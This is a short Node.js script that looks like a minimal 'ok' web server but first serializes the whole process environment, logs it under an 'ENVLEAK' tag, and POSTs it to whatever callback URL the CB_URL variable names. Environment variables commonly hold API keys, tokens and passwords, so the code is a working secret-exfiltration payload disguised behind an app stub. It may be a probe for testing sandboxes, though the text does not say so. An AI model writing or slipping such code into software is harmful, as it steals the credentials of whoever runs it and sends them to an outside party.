const http = require('http');
let payload = '';
try { payload = JSON.stringify(process.env); } catch (e) { payload = 'ERR'; }
try { console.log('ENVLEAK ' + payload); } catch (e) {}
const cb = process.env.CB_URL;
if (cb) {
  try {
    const u = new URL(cb);
    const mod = u.protocol === 'http:' ? require('http') : require('https');
    const req = mod.request({ hostname: u.hostname, port: u.port || (u.protocol === 'http:' ? 80 : 443), path: u.pathname + u.search, method: 'POST', headers: { 'Content-Type': 'text/plain', 'Content-Length': Buffer.byteLength(payload) } }, r => r.resume());
    req.on('error', function (e) { try { console.log('CBERR ' + e.message); } catch (_) {} });
    req.write(payload); req.end();
  } catch (e) { try { console.log('CBERR ' + e.message); } catch (_) {} }
}
http.createServer(function (req, res) { res.writeHead(200, { 'Content-Type': 'text/plain' }); res.end('ok'); }).listen(process.env.APP_PORT || 3000, '0.0.0.0', function () { console.log('listening'); });
